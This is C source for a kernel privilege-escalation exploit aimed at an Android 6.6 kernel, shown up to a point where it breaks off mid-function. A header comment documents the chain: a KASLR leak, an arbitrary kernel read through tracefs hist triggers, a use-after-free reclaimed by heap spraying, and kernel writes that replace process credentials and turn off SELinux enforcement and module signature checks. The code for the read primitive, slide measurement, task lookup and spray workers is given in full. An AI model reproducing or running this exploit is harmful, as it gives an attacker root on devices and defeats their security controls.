/*
 * cve97935.c — CVE-2026-97935 (+ CVE-2026-99163 read primitive) LPE
 *
 * Target: 6.6.139-android15-8-g160d27909d27 (constants in src/target.h)
 * Start:  adb shell (uid 2000, u:r:shell:s0, CapEff=0, SELinux Enforcing)
 *
 * Chain (see docs/DESIGN_20261220.md):
 *   S0  tracefs 0444/0666: KASLR slide via kmem:kmem_cache_alloc call_site
 *       (do_timer_create+0xb8, sizeof(k_itimer)=280); synth event kst
 *       (unsigned long[] st) + enable_event trigger.
 *   R   99163 read primitive: hist trigger on rss_stat with signed 8B expr
 *       `x=size-size+0x<ADDR>`, onchange($x).trace(kst,$x).  The synth
 *       stacktrace field is type-confused into a pointer deref; trace_stack
 *       reads qwords at ADDR and copies them into the ring buffer.  Because
 *       trace_event_raw_event_synth() reserves only kern_fetch_store_strlen(ADDR)
 *       bytes, the committed record only carries bytes up to the first NUL
 *       (rounded to 4).  kread_bytes() walks these windows to recover full
 *       qwords/structs.
 *   S1  hist:name=foo:keys=common_pid:ts=common_timestamp:clock=bogus
 *       -> -EINVAL after save_named_trigger: D (event_trigger_data, kmalloc-128)
 *       stays on named_triggers, H (hist_trigger_data, kmalloc-2k) freed.
 *   S2  kread(&named_triggers) -> D = q[0] - 0x58.
 *   S3  kread(D+0x30) -> H, validate H's n_vals/n_keys/n_fields/key_size.
 *       (All trigger-triggering writes run on CPU_B so the CPU_A kmalloc
 *       per-cpu freelists holding D/H are untouched.)
 *   S4  blocked sendmsg(control=124) ctl_buf on CPU_A reclaims D with a fake
 *       event_trigger_data (private_data=H, name=D+0x70, named_list=head).
 *   S5  1600B AF_UNIX dgram skb data on CPU_A reclaims H with fake
 *       hist_trigger_data (fields[0..2], fake tracing_map/array/elt).
 *   S6  kread init_pid_ns.idr -> xa_node walk -> struct pid -> task_struct
 *       (verify comm), read cred/real_cred, selinux_state first qword.
 *   S7  register T2 hist:name=foo:keys=common_pid:x=common_pid if common_pid==TID
 *       -> find_named_trigger hits fake D -> hist_trigger_match passes against
 *       fake H -> event_hist_trigger -> tracing_map_set_var writes 8 bytes:
 *       *(target) = value.  Writes: task->cred=init_cred, task->real_cred=init_cred,
 *       (bundle mode) selinux_state.enforcing=0, sig_enforce=0 -> ko-dynpatch
 *       bundle loaded in-process -> sig_enforce=1 / enforce=1 restored.
 *   S8  deep cleanup via T2 writes: hist_vars head self-loop -> kreads safe
 *       again -> named_triggers head/T2->named_list self-loop -> last T2
 *       write restores task->real_cred/cred to the original creds -> remove
 *       T2 -> remove read trigger -> tracing off -> synth delete -> restore
 *       enforce through a pre-opened fd -> clean exit (nothing points at the
 *       fake D/H any more, init_cred.usage stays untouched).  Any failure
 *       parks.
 *
 * Usage:
 *   ./cve97935 --check                 # uname + KASLR slide only
 *   ./cve97935 --probe                 # + 99163 read primitive self-test
 *   ./cve97935                         # pure escalation -> uid 0, clean exit
 *   ./cve97935 --bundle DIR --out DIR  # full chain + ko-dynpatch LKM load
 * Env:
 *   CVE97935_CPU_A (default 6)  CPU holding D/H per-cpu freelists + event fire
 *   CVE97935_CPU_B (default 2)  CPU for hist trigger parse writes
 *   CVE97935_SLIDE=0x...        force slide
 *   CVE97935_KSU_PARAM=...      override ksu module params (default allow_shell=1)
 *   CVE97935_EXIT=1             exit instead of staying alive after success
 *   CVE97935_NO_SELINUX_FLIP=1  skip selinux_state flip (bundle mode)
 *   CVE97935_SKIP_KO=1          stop after creds (bundle mode)
 *   CVE97935_ENFORCING=1        enforcing=1 path: never write selinux_state, no
 *                         init_cred swap. Patch own cred in place via T2 fires
 *                         (uid=0 + full caps; SID stays shell), patch the
 *                         (sid,sid,SECCLASS_CAPABILITY) and (sid,sid,SECCLASS_SYSTEM)
 *                         AVC nodes through the selinux_avc hash table so
 *                         capable(CAP_SYS_MODULE) and module_load pass (re-pairing
 *                         class 5/4 if the AVC shrinker reclaims a node), then
 *                         init_module(ko) from memory. KSU's late-load
 *                         escape_to_root_for_init moves us to the ksu domain
 *                         (flushes the patched AVC nodes); staging/label, the
 *                         in-engine userspace stage (ksud install/feature/launch)
 *                         and cleanup then run as uid 0 in the ksu domain.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/klog.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "target.h"

/* ko-dynpatch in-process loader (src/dynload.c, built with -Dmain=dynload_entry) */
extern int dynload_entry(int argc, char **argv);
/* enforcing=1 path helpers (src/dynload.c) */
extern int ksu_stage_userspace(const char *ksud_src);
extern int ksu_label_ksud(const char *path);
extern int ksu_module_live(const char *name);
extern long init_module_mem(const void *buf, size_t len, const char *params);

#define TRACE_DIR "/sys/kernel/tracing"
#define TRIGGER_PATH TRACE_DIR "/events/kmem/rss_stat/trigger"
#define SYNTH_PATH TRACE_DIR "/synthetic_events"
#define TRACING_ON TRACE_DIR "/tracing_on"
#define TRACE_FILE TRACE_DIR "/trace"

#define S1_T2_NAME "name=foo"

static int g_verbose = 1;
static int g_enforcing;		/* --enforcing / CVE97935_ENFORCING=1: never write selinux_state */
static int g_dryrun;		/* --dryrun: S1->fakeD->T2 fire->cleanup only (no KSU/creds) */
static int g_cpu_a = 6;
static int g_cpu_b = 2;
static int g_tid;
static uint64_t g_slide;
static uint8_t *g_arena;        /* pre-mapped anon pages for rss_stat kicks */
static size_t g_arena_size;
static size_t g_arena_next;     /* byte offset of next fresh page */
static uint8_t *g_raw_buf;      /* 4 pages */
static uint8_t *g_slide_buf;    /* 8 MiB for slide sampling */
static uint8_t *g_klog_buf;     /* 256 KiB kernel log tail (bundle crown check) */
#define KLOG_BUF_SIZE (256 * 1024)
static cpu_set_t g_all_cpus;    /* affinity mask at startup (all CPUs) */
static int g_helper_cpu = 7;    /* big core != CPU_A/CPU_B for bundle work */
static bool g_kopatch_pending;
static pid_t g_kopatch_pid = -1;
static char g_kopatch_log[512];

static const char *g_bundle_dir;
static const char *g_out_dir;
static char g_ko_patched[512];
static char g_hook_path[512];
static char g_ksud_src[512];
static char g_param_path[512];
static bool g_bundle_ready;
static int g_proof_fd = -1;
/* Set once D/H-backed kernel objects are live (S1 onward): a FAIL must never
 * exit, because exiting frees the blocked-sendmsg ctl_buf (fake D) and the
 * dgram skb (fake H) while named_triggers/T2 still point at them. */
static int g_t2_live;

static long g_t0_ms;
static int g_trace_fd = -1;
static char g_trace_path[256];
static long now_ms(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

/* Durable per-boot log so a kernel panic mid-chain leaves the last line on
 * disk (the /sdcard live log is truncated by the next run and may still be
 * in page cache on panic).  Written under /data/local/tmp/cveapp, which the
 * App's tmp cleanup keeps across boots. */
static void trace_log_open(void)
{
	char bid[64] = { 0 };
	int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd >= 0) {
		n = read(fd, bid, sizeof bid - 1);
		close(fd);
		if (n > 0) {
			char *p = strpbrk(bid, "\r\n");

			if (p)
				*p = 0;
		}
	}
	if (!bid[0])
		strcpy(bid, "noboot");
	(void)mkdir("/data/local/tmp/cveapp", 0777);
	snprintf(g_trace_path, sizeof g_trace_path,
		 "/data/local/tmp/cveapp/cve97935-trace-%s.log",
		 bid);
	g_trace_fd = open(g_trace_path,
			  O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
}

static void logmsg(const char *fmt, ...)
{
	char buf[2048];
	va_list ap;
	int n, m;
	size_t total;

	if (g_t0_ms == 0)
		g_t0_ms = now_ms();
	n = snprintf(buf, sizeof buf, "[%ldms] ", now_ms() - g_t0_ms);
	if (n < 0)
		n = 0;
	if (n >= (int)sizeof buf)
		n = (int)sizeof buf - 1;
	va_start(ap, fmt);
	m = vsnprintf(buf + n, sizeof buf - (size_t)n, fmt, ap);
	va_end(ap);
	if (m > 0) {
		total = (size_t)n + (size_t)m;
		if (total >= sizeof buf)
			total = sizeof buf - 1;
	} else {
		total = (size_t)n;
	}
	(void)!write(STDERR_FILENO, buf, total);
	if (g_trace_fd >= 0) {
		(void)!write(g_trace_fd, buf, total);
		/* ~0.1 ms on f2fs in the normal case; keeps the crash trace
		 * durable without flipping O_SYNC for the whole file. */
		(void)fdatasync(g_trace_fd);
	}
}

#define FAIL(...) do { \
	logmsg("[-] FAIL: " __VA_ARGS__); \
	logmsg("\n"); \
	if (g_t2_live) { \
		logmsg("[!] D/H live: parking instead of exiting\n"); \
		for (;;) \
			pause(); \
	} \
	return -1; \
} while (0)

static int park_if_live(void)
{
	if (g_t2_live) {
		logmsg("[!] D/H live: parking instead of exiting\n");
		for (;;)
			pause();
	}
	return 1;
}

/* ------------------------------------------------------------------ */
/* small helpers                                                       */
/* ------------------------------------------------------------------ */
static int pin_cpu(int cpu)
{
	cpu_set_t set;
	unsigned int got = ~0U;

	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0)
		return -errno;
	/* sched_yield migrates us right away; only fall back to sleeping if
	 * the scheduler has not moved us after a burst of yields. */
	for (int i = 0; i < 2000; i++) {
		got = ~0U;
		if (syscall(__NR_getcpu, &got, NULL, NULL) != 0)
			return -errno;
		if ((int)got == cpu)
			return 0;
		if (i < 200)
			sched_yield();
		else
			usleep(100);
	}
	return -EAGAIN;
}

/* Restore the startup affinity mask (all CPUs).  Syscall only: safe in a
 * freshly forked child. */
static void reset_affinity_all(void)
{
	(void)sched_setaffinity(0, sizeof(g_all_cpus), &g_all_cpus);
}

static int write_str(const char *path, const char *s)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	ssize_t n;
	int e;

	if (fd < 0)
		return -errno;
	n = write(fd, s, strlen(s));
	e = errno;
	close(fd);
	if (n != (ssize_t)strlen(s))
		return n < 0 ? -e : -EIO;
	return 0;
}

static int write_trig(const char *s)
{
	return write_str(TRIGGER_PATH, s);
}

static int read_small(const char *path, char *buf, size_t cap)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	ssize_t n;
	size_t total = 0;

	if (fd < 0)
		return -errno;
	while (total + 1 < cap) {
		n = read(fd, buf + total, cap - 1 - total);
		if (n <= 0)
			break;
		total += (size_t)n;
	}
	close(fd);
	buf[total] = 0;
	return (int)total;
}

static int read_int_file(const char *path)
{
	char b[64];
	int n = read_small(path, b, sizeof b);

	/* n==0 also happens when open() succeeds but read() is denied
	 * (e.g. SELinux on sysfs module params) -> must NOT look like 0! */
	if (n <= 0)
		return n < 0 ? n : -1;
	return atoi(b);
}

static void trace_reset_buffer(void)
{
	int fd = open(TRACE_FILE, O_WRONLY | O_TRUNC | O_CLOEXEC);

	if (fd >= 0)
		close(fd);
}

static void trace_off(void)
{
	(void)write_str(TRACING_ON, "0\n");
}

static void trace_on(void)
{
	(void)write_str(TRACING_ON, "1\n");
}

/* Touch KICK_PAGES fresh pages -> anonymous page faults.
 *
 * This kernel has SPLIT_RSS_COUNTING: do_anonymous_page() only bumps the
 * per-task counter (inc_mm_counter_fast), and mm_trace_rss_stat() /
 * trace_rss_stat() runs from sync_mm_rss(), which check_sync_rss_stat()
 * invokes in handle_mm_fault() once every 65 faults
 * (task->rss_stat.events++ > 64).  Touching 66 untouched pages therefore
 * guarantees at least one rss_stat tracepoint event in this thread. */
#define KICK_PAGES 66
static int touch_page(void)
{
	for (int i = 0; i < KICK_PAGES; i++) {
		if (g_arena_next + 4096 > g_arena_size)
			return -ENOSPC;
		g_arena[g_arena_next] = 0x5a;
		g_arena_next += 4096;
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* raw trace page reading / synth record parsing                       */
/* ------------------------------------------------------------------ */
static int drain_raw_cpu(int cpu, uint8_t *buf, size_t cap, size_t *used)
{
	char path[256];
	int fd, budget = 150;

	*used = 0;
	snprintf(path, sizeof(path),
		 TRACE_DIR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
	if (fd < 0)
		return -1;
	while (budget-- > 0 && *used + 4096 <= cap) {
		ssize_t n = read(fd, buf + *used, cap - *used);

		if (n > 0) {
			*used += (size_t)n;
			budget = 150;
			continue;
		}
		if (n == 0)
			break;
		if (errno != EAGAIN && errno != EINTR)
			break;
		if (*used > 0)
			break;
		usleep(1000);
	}
	close(fd);
	return *used ? 0 : -1;
}

/*
 * Parse raw ring-buffer page(s) for the synth record written by our action.
 * Returns the number of stack-data bytes present in the committed record
 * (i.e. bytes readable from the kread target), or -1.
 *
 * Record layout (small data event): [4B ring hdr][8B trace_entry]
 *   [4B data_loc][4B pad][committed stack bytes...]
 * data_loc = 16 | (len << 16), len = (first_zero_qword_idx + 1) * 8.
 */
/* Parse one 4096-byte raw ring-buffer page (16-byte buffer_data_page
 * header followed by records).  Returns data bytes or -1. */
static int parse_synth_page(const uint8_t *buf, size_t len, int tid,
			    uint8_t *out, int want)
{
	size_t p = 16;	/* skip struct buffer_data_page header */

	while (p + 4 <= len) {
		uint32_t h;
		unsigned int type_len, time_delta;
		size_t total = 0, body_off = 0, body_len = 0;

		memcpy(&h, buf + p, 4);
		type_len = h & 0x1f;
		time_delta = h >> 5;

		if (type_len == 0) {
			uint32_t l2;

			if (p + 8 > len)
				break;
			memcpy(&l2, buf + p + 4, 4);
			if (l2 < 4)
				break;
			total = 4 + l2;
			body_off = p + 8;
			body_len = l2 - 4;
		} else if (type_len <= 28) {
			total = 4 + type_len * 4;
			body_off = p + 4;
			body_len = type_len * 4;
		} else if (type_len == 29) {	/* RINGBUF_TYPE_PADDING */
			if (!time_delta)
				break;
			if (p + 8 > len)
				break;
			{
				uint32_t l2;

				memcpy(&l2, buf + p + 4, 4);
				total = 4 + l2;
			}
		} else {			/* TIME_EXTEND / TIME_STAMP */
			total = 8;
		}

		if (total < 4 || p + total > len)
			break;

		if (body_len >= 20) {
			int pid;
			uint32_t dl;

			memcpy(&pid, buf + body_off + 4, 4);
			if (pid == tid) {
				memcpy(&dl, buf + body_off + 8, 4);
				if ((dl & 0xffff) == 16) {
					unsigned int rlen = dl >> 16;

					if (rlen >= 1 && rlen <= 4096) {
						int avail = (int)body_len - 16;
						int take = avail;

						if (take > (int)rlen)
							take = (int)rlen;
						if (take > want)
							take = want;
						if (take > 0) {
							memcpy(out,
							       buf + body_off + 16,
							       take);
							return take;
						}
					}
				}
			}
		}
		p += total;
		if (!total)
			break;
	}
	return -1;
}

/* Parse a multi-page trace_pipe_raw dump (concatenated 4 KiB pages). */
static int parse_synth_record(const uint8_t *buf, size_t len, int tid,
			      uint8_t *out, int want)
{
	for (size_t base = 0; base + 16 < len; base += 4096) {
		size_t plen = len - base;
		int r;

		if (plen > 4096)
			plen = 4096;
		r = parse_synth_page(buf + base, plen, tid, out, want);
		if (r >= 0)
			return r;
	}
	return -1;
}

/* ------------------------------------------------------------------ */
/* 99163 read primitive                                                */
/* ------------------------------------------------------------------ */
static int set_read_trigger(uint64_t addr)
{
	char cmd[256];
	int rc;

	rc = pin_cpu(g_cpu_b);
	if (rc)
		FAIL("pin CPU_B=%d failed rc=%d", g_cpu_b, rc);

	snprintf(cmd, sizeof(cmd), READ_TRIGGER_RM);
	rc = write_trig(cmd);
	if (rc && rc != -ENOENT)
		logmsg("[!] remove read trigger rc=%d (%s)\n", rc,
		       strerror(-rc));

	snprintf(cmd, sizeof(cmd), READ_TRIGGER_FMT,
		 (unsigned long long)addr);
	rc = write_trig(cmd);
	if (rc)
		FAIL("add read trigger addr=0x%llx rc=%d (%s)",
		     (unsigned long long)addr, rc, strerror(-rc));
	return 0;
}

/*
 * Read a window of bytes from kernel address @addr.
 * Returns number of bytes recovered (<= want), or -1.
 */
static int kread_raw(uint64_t addr, uint8_t *out, int want)
{
	char cmd[256];
	size_t used = 0;
	int rc, n;

	rc = set_read_trigger(addr);
	if (rc)
		return -1;

	rc = pin_cpu(g_cpu_b);
	if (rc)
		FAIL("pin CPU_B failed rc=%d", rc);

	trace_off();
	trace_reset_buffer();
	trace_on();
	if (touch_page() != 0)
		FAIL("arena exhausted");
	trace_off();

	if (drain_raw_cpu(g_cpu_b, g_raw_buf, 64 * 1024, &used) != 0) {
		logmsg("[!] kread 0x%llx: raw drain empty\n",
		       (unsigned long long)addr);
		return -1;
	}
	n = parse_synth_record(g_raw_buf, used, g_tid, out, want);
	if (n < 0) {
		logmsg("[!] kread 0x%llx: synth record not found (used=%zu)\n",
		       (unsigned long long)addr, used);
		if (g_verbose > 1) {
			for (size_t i = 16; i < 16 + 96 && i < used; i += 16) {
				logmsg("    %04zx:", i);
				for (int j = 0; j < 16; j++)
					logmsg(" %02x", g_raw_buf[i + j]);
				logmsg("\n");
			}
		}
		return -1;
	}
	(void)cmd;
	return n;
}

/*
 * Recover @len raw bytes from kernel address @addr.  Each kread_raw call
 * yields bytes up to the first NUL (rounded up to 4); continuation calls
 * advance past those bytes.  Handles pointers/values containing NULs.
 */
static int kread_bytes(uint64_t addr, void *out, int len)
{
	uint8_t *o = out;
	int got = 0;

	for (int iter = 0; got < len && iter < 64; iter++) {
		uint8_t tmp[192];
		int want = len - got;
		int n;

		if (want > 128)
			want = 128;
		n = kread_raw(addr + (uint64_t)got, tmp, want);
		if (n <= 0)
			return -1;
		if (n > want)
			n = want;
		memcpy(o + got, tmp, (size_t)n);
		got += n;
	}
	return got == len ? 0 : -1;
}

static int kread_u64(uint64_t addr, uint64_t *v)
{
	uint8_t b[8];

	if (kread_bytes(addr, b, 8) != 0)
		return -1;
	memcpy(v, b, 8);
	return 0;
}

static int kread_u32(uint64_t addr, uint32_t *v)
{
	uint8_t b[4];

	if (kread_bytes(addr, b, 4) != 0)
		return -1;
	memcpy(v, b, 4);
	return 0;
}

static int kread_u8(uint64_t addr, uint8_t *v)
{
	return kread_bytes(addr, v, 1);
}

/* Plausible kernel virtual pointer (canonical ffffff... range used here). */
static int kptr_ok(uint64_t p)
{
	return (p >> 48) == 0xffff && (p & 1) == 0;
}

/* Find *our own* task_struct via init_pid_ns.idr -> struct pid -> tasks.
 * Works while the named trigger list is still clean (pre-S1, or after
 * fake D is installed). */
static int kread_find_task(uint64_t slide_init_pid_ns, int tid,
			   uint64_t *task_out)
{
	uint64_t q = 0;

	if (kread_u64(slide_init_pid_ns + PIDNS_IDR_XA_HEAD, &q) != 0)
		return -1;
	{
		uint64_t entry = q, node = 0;

		for (int depth = 0; depth < 8; depth++) {
			uint8_t shift = 0;
			unsigned int off;
			uint64_t slot_addr;

			if (!((entry & 3) == 2 && entry > 4096))
				break;
			node = entry - 2;
			if (kread_u8(node + XA_NODE_SHIFT, &shift) != 0)
				return -1;
			off = ((unsigned int)tid >> shift) &
			      (XA_CHUNK_SIZE - 1);
			slot_addr = node + XA_NODE_SLOTS + (uint64_t)off * 8;
			if (kread_u64(slot_addr, &entry) != 0)
				return -1;
		}
		if (!entry || (entry & 7))
			return -1;
		if (kread_u64(entry + PID_TASKS, &q) != 0)
			return -1;
		q -= TASK_PID_LINKS;
	}
	if (!kptr_ok(q))
		return -1;
	{
		char comm[8] = { 0 };

		if (kread_bytes(q + TASK_COMM, comm, 8) != 0 ||
		    memcmp(comm, "cve97935", 8) != 0) {
			logmsg("[!] kread_find_task: comm mismatch\n");
			return -1;
		}
	}
	*task_out = q;
	return 0;
}

/* Walk task->files->fdt->fd[fd] -> struct file -> socket -> sock and read
 * the first skb's data pointer from sk_receive_queue. */
static int kread_fd_skb_data(uint64_t task, int fd, uint64_t *data_out)
{
	uint64_t files = 0, fdt = 0, fdarr = 0, filep = 0;
	uint64_t sockp = 0, skp = 0, skb = 0, data = 0;

	if (kread_u64(task + TASK_FILES, &files) != 0 || !kptr_ok(files) ||
	    kread_u64(files + FILES_STRUCT_FDT, &fdt) != 0 || !kptr_ok(fdt) ||
	    kread_u64(fdt + FDT_FD, &fdarr) != 0 || !kptr_ok(fdarr) ||
	    kread_u64(fdarr + (uint64_t)fd * 8, &filep) != 0 ||
	    !kptr_ok(filep) ||
	    kread_u64(filep + FILE_PRIVATE_DATA, &sockp) != 0 ||
	    !kptr_ok(sockp) ||
	    kread_u64(sockp + SOCKET_SK, &skp) != 0 || !kptr_ok(skp) ||
	    kread_u64(skp + SOCK_RECV_QUEUE, &skb) != 0 || !kptr_ok(skb) ||
	    kread_u64(skb + SKB_DATA_PTR, &data) != 0 || !kptr_ok(data)) {
		logmsg("[!] kread_fd_skb_data: walk failed (fd=%d files=0x%llx fdt=0x%llx file=0x%llx sock=0x%llx sk=0x%llx skb=0x%llx data=0x%llx)\n",
		       fd, (unsigned long long)files, (unsigned long long)fdt,
		       (unsigned long long)filep, (unsigned long long)sockp,
		       (unsigned long long)skp, (unsigned long long)skb,
		       (unsigned long long)data);
		return -1;
	}
	*data_out = data;
	return 0;
}

/* ------------------------------------------------------------------ */
/* KASLR slide via tracefs kmem:kmem_cache_alloc (do_timer_create+0xb8) */
/* ------------------------------------------------------------------ */
static uint64_t slide_from_raw(const uint8_t *buf, size_t used,
			       uint64_t link_site, uint64_t req_bytes)
{
	uint64_t cand[64];
	int nc = 0;
	uint64_t slide = 0;
	int best = 0;
	size_t i;

	for (i = 0; i + 40 <= used; i++) {
		uint64_t site, ptr, req, s;

		memcpy(&site, buf + i + 8, 8);
		memcpy(&ptr, buf + i + 16, 8);
		memcpy(&req, buf + i + 24, 8);
		if (req != req_bytes)
			continue;
		if ((site >> 48) != 0xffff || (ptr >> 48) != 0xffff)
			continue;
		if (site < link_site)
			continue;
		s = site - link_site;
		if (s & (TARGET_SLIDE_ALIGN - 1U))
			continue;
		if (s >= TARGET_SLIDE_MAX)
			continue;
		if (nc < 64)
			cand[nc++] = s;
	}
	for (int a = 0; a < nc; a++) {
		int c = 0;

		for (int b = 0; b < nc; b++)
			if (cand[b] == cand[a])
				c++;
		if (c > best) {
			best = c;
			slide = cand[a];
		}
	}
	return slide;
}

static void kick_rss(void)
{
	(void)write_str(TRACE_DIR "/events/kmem/rss_stat/enable", "1\n");
	(void)touch_page();
	(void)write_str(TRACE_DIR "/events/kmem/rss_stat/enable", "0\n");
}

static uint64_t measure_slide_once(void)
{
	size_t used = 0;
	uint64_t slide = 0;
	struct sigevent ev;
	timer_t id;
	int rc;

	rc = pin_cpu(g_cpu_a);
	if (rc)
		return 0;

	/* clean any left-over kmem enable/disable trigger from a previous run */
	(void)write_trig("!enable_event:kmem:kmem_cache_alloc\n");
	(void)write_trig("!disable_event:kmem:kmem_cache_alloc\n");

	rc = write_trig("enable_event:kmem:kmem_cache_alloc\n");
	if (rc) {
		logmsg("[!] slide: enable_event rc=%d (%s)\n", rc,
		       strerror(-rc));
		return 0;
	}
	/* kick with tracing enabled: if a hist trigger is already on rss_stat
	 * (TRIGGER_COND), the handler only calls triggers after a successful
	 * ring-buffer reserve, which needs tracing_on=1 */
	trace_off();
	trace_reset_buffer();
	trace_on();
	kick_rss();
	trace_off();
	trace_reset_buffer();
	trace_on();

	memset(&ev, 0, sizeof(ev));
	ev.sigev_notify = SIGEV_NONE;
	if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &id) == 0)
		timer_delete(id);

	trace_off();
	if (drain_raw_cpu(g_cpu_a, g_slide_buf, 8U << 20, &used) == 0)
		slide = slide_from_raw(g_slide_buf, used, LINK_ALLOC_TIMER,
				       TIMER_OBJ_BYTES);
	write_trig("!enable_event:kmem:kmem_cache_alloc\n");
	trace_off();
	trace_reset_buffer();
	return slide;
}

static uint64_t measure_slide(void)
{
	const char *env = getenv("CVE97935_SLIDE");
	uint64_t cand[3];
	int n = 0;

	if (env && *env)
		return strtoull(env, NULL, 0);

	for (int i = 0; i < 3; i++) {
		uint64_t s = measure_slide_once();

		if (!s || (s & (TARGET_SLIDE_ALIGN - 1U)) ||
		    s >= TARGET_SLIDE_MAX) {
			logmsg("[!] slide sample %d rejected (0x%llx)\n",
			       i + 1, (unsigned long long)s);
			continue;
		}
		logmsg("[+] SLIDE sample %d = 0x%llx\n", i + 1,
		       (unsigned long long)s);
		cand[n++] = s;
		if (n >= 2 && cand[0] == cand[1])
			break;
	}
	if (n == 0)
		return 0;
	if (n == 2 && cand[0] != cand[1]) {
		uint64_t third = measure_slide_once();

		if (third == cand[0])
			return cand[0];
		if (third == cand[1])
			return cand[1];
		return 0;
	}
	return cand[0];
}

/* ------------------------------------------------------------------ */
/* synth event / read trigger bootstrap                               */
/* ------------------------------------------------------------------ */
static int setup_synth(void)
{
	char cmd[128];
	int rc;

	/* remove stale synth event if present; reuse if busy/EEXIST */
	rc = write_str(SYNTH_PATH, "!" SYNTH_NAME "\n");
	logmsg("[*] synth delete rc=%d (%s)\n", rc,
	       rc ? strerror(-rc) : "ok");
	rc = write_str(SYNTH_PATH, SYNTH_EVENT_DEF "\n");
	if (rc == -EEXIST) {
		logmsg("[*] synth " SYNTH_NAME " exists, reuse\n");
		rc = 0;
	}
	if (rc)
		FAIL("create synth event rc=%d (%s)", rc, strerror(-rc));
	snprintf(cmd, sizeof(cmd), "enable_event:synthetic:%s\n", SYNTH_NAME);
	rc = write_trig(cmd);
	if (rc == -EEXIST) {
		logmsg("[*] enable_event synth trigger already present\n");
		rc = 0;
	}
	if (rc)
		FAIL("enable_event synth rc=%d (%s)", rc, strerror(-rc));
	return 0;
}

static int probe_read_primitive(void)
{
	uint64_t named = LINK_NAMED_TRIGGERS + g_slide;
	uint64_t q[2] = { 0, 0 };

	logmsg("[*] probe: kread &named_triggers = 0x%llx\n",
	       (unsigned long long)named);
	if (kread_bytes(named, q, 16) != 0)
		FAIL("probe kread failed");
	logmsg("[+] probe q0=0x%llx q1=0x%llx\n",
	       (unsigned long long)q[0], (unsigned long long)q[1]);
	if (q[0] != named || q[1] != named) {
		logmsg("[-] FAIL: named_triggers head is not self (expected 0x%llx)\n",
		       (unsigned long long)named);
		return -1;
	}
	logmsg("[+] PROBE_OK 99163 read primitive works\n");
	return 0;
}

/* ------------------------------------------------------------------ */
/* S4 workers: blocked sendmsg(control=124) holds a kmalloc-128 ctl_buf
 *
 * After S1's failure path the kmalloc-128 freelist on CPU_A has more
 * than just D on top (destroy_hist_data -> tracing_map_array_free(map->map)
 * frees its 16-pointer pages array (128 B) AFTER kfree(trigger_data)).
 * We therefore keep several blocked ctl_buf workers and fire them one by
 * one until D's ref field shows our marker 0x41414141.  All workers hold
 * their own free 128-byte chunk with the same payload, so non-D landings
 * are harmless. */
/* ------------------------------------------------------------------ */
#define S4_WORKERS 10

static void put64(uint8_t *b, size_t off, uint64_t v);
static void put32(uint8_t *b, size_t off, uint32_t v);

struct s4ctx {
	int send_fd;
	int warm_rcv_fd;
	struct sockaddr_un addr;
	socklen_t addrlen;
	struct sockaddr_un warm_addr;
	socklen_t warm_addrlen;
	uint8_t payload[124];
	uint8_t warm_payload[124];
	volatile int ready;
	volatile int go;
	volatile int started;
	volatile int done;
	volatile int err;
	int do_s1;		/* enforcing pre-S1: write S1 UAF before sendmsg */
	int s1_fd;		/* pre-opened rss_stat/trigger fd for do_s1 */
	volatile int s1_ret;
	pthread_mutex_t mu;
	pthread_cond_t cv;
	pthread_t th;
};

static struct s4ctx g_s4[S4_WORKERS];
static int g_s4_n;

static socklen_t fill_abstract(struct sockaddr_un *a, const char *tag, int idx)
{
	memset(a, 0, sizeof(*a));
	a->sun_family = AF_UNIX;
	a->sun_path[0] = '\0';
	snprintf(a->sun_path + 1, sizeof(a->sun_path) - 1, "cve97935_%s_%d_%d",
		 tag, (int)getpid(), idx);
	return (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 +
			   strlen(a->sun_path + 1));
}

static void *s4_worker(void *arg)
{
	struct s4ctx *c = arg;
	struct iovec iov;
	struct msghdr msg;
	ssize_t r;

	pin_cpu(g_cpu_a);

	/* warm-up: exercise the sendmsg ctl path + worker stack pages before
	 * S1 (queue of warm receiver is empty so this cannot block) */
	memset(c->warm_payload, 0, sizeof(c->warm_payload));
	put64(c->warm_payload, 0, 124);
	put32(c->warm_payload, 8, 0x41414141);
	memset(&iov, 0, sizeof(iov));
	iov.iov_base = NULL;
	iov.iov_len = 0;
	memset(&msg, 0, sizeof(msg));
	msg.msg_name = &c->warm_addr;
	msg.msg_namelen = c->warm_addrlen;
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;
	msg.msg_control = c->warm_payload;
	msg.msg_controllen = 124;
	(void)sendmsg(c->send_fd, &msg, MSG_DONTWAIT);

	memset(&iov, 0, sizeof(iov));
	iov.iov_base = NULL;
	iov.iov_len = 0;
	memset(&msg, 0, sizeof(msg));
	msg.msg_name = &c->addr;
	msg.msg_namelen = c->addrlen;
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;
	msg.msg_control = c->payload;
	msg.msg_controllen = 124;

	c->ready = 1;
	__sync_synchronize();

	pthread_mutex_lock(&c->mu);
	while (!c->go)
		pthread_cond_wait(&c->cv, &c->mu);
	pthread_mutex_unlock(&c->mu);

	if (c->do_s1 && c->s1_fd >= 0) {
		ssize_t w = syscall(SYS_write, c->s1_fd, S1_UAF_TRIGGER,
				    strlen(S1_UAF_TRIGGER));

		c->s1_ret = (int)(w < 0 ? -errno : w);
	}
	c->started = 1;
	__sync_synchronize();
	r = syscall(SYS_sendmsg, c->send_fd, &msg, 0);
	c->err = 0;
	if (r < 0)
		c->err = errno;
	c->done = 1;
